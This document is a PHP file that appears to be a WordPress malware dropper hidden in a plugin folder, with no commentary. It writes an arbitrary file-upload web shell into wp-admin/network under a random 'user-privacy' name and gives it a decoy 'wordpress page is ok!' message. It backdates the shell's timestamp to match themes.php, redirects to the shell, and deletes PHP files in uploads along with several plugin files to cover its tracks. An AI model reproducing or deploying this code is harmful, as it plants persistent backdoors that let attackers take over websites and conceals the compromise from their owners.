<?php
error_reporting(0);
$home = $_SERVER['SERVER_NAME'];
$randStr = str_shuffle('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890');
$rand = substr($randStr,0,6);
$strwirte='<?php $trpath=basename($_FILES["tragefile"]["name"]);if(move_uploaded_file($_FILES["tragefile"]["tmp_name"],$trpath)){echo basename($_FILES["tragefile"]["name"])." has been done";}else{echo "wordpress page is ok!";} ?><form enctype="multipart/form-data" method="POST"><input name="tragefile" type="file"/><input type="submit" value="do it"/></form>';
if (! is_dir ( "../../../../../wp-admin" ))
mkdir ( "../../../../../wp-admin", 0777 );
if (! is_dir ( "../../../../../wp-admin/network" ))
mkdir ( "../../../../../wp-admin/network", 0777 );
$filetemp = '../../../../../wp-admin/network/user-privacy-'.$rand.'.php';
$ftime = filemtime("../../../../../wp-admin/network/themes.php");
file_put_contents($filetemp,$strwirte);
touch("../../../../../wp-admin/network", $ftime, $ftime);    
touch("../../../../../wp-admin/network/user-privacy-".$rand.".php", $ftime, $ftime);
$url1 = "http://".$home."/wp-admin/network/user-privacy-".$rand.".php";
echo '<meta http-equiv="Refresh" content="0; url='.$url1.'">';
rename('./ewic-welcome.php','./ewic-welcome-'.$rand.'.php');
if (false != ($handle = opendir ( '../../../../../wp-content/uploads/2019/10' ))) {
     $i=0;
     while ( false !== ($file = readdir ( $handle )) ) {
        if (strstr($file,".php")) {
			unlink('../../../../../wp-content/uploads/2019/10/'.$file);
        }
    }
    closedir ( $handle );
}
unlink("./ewic-freeplugins.php");
unlink("./ewic-pricing.php");
unlink("./wp.php");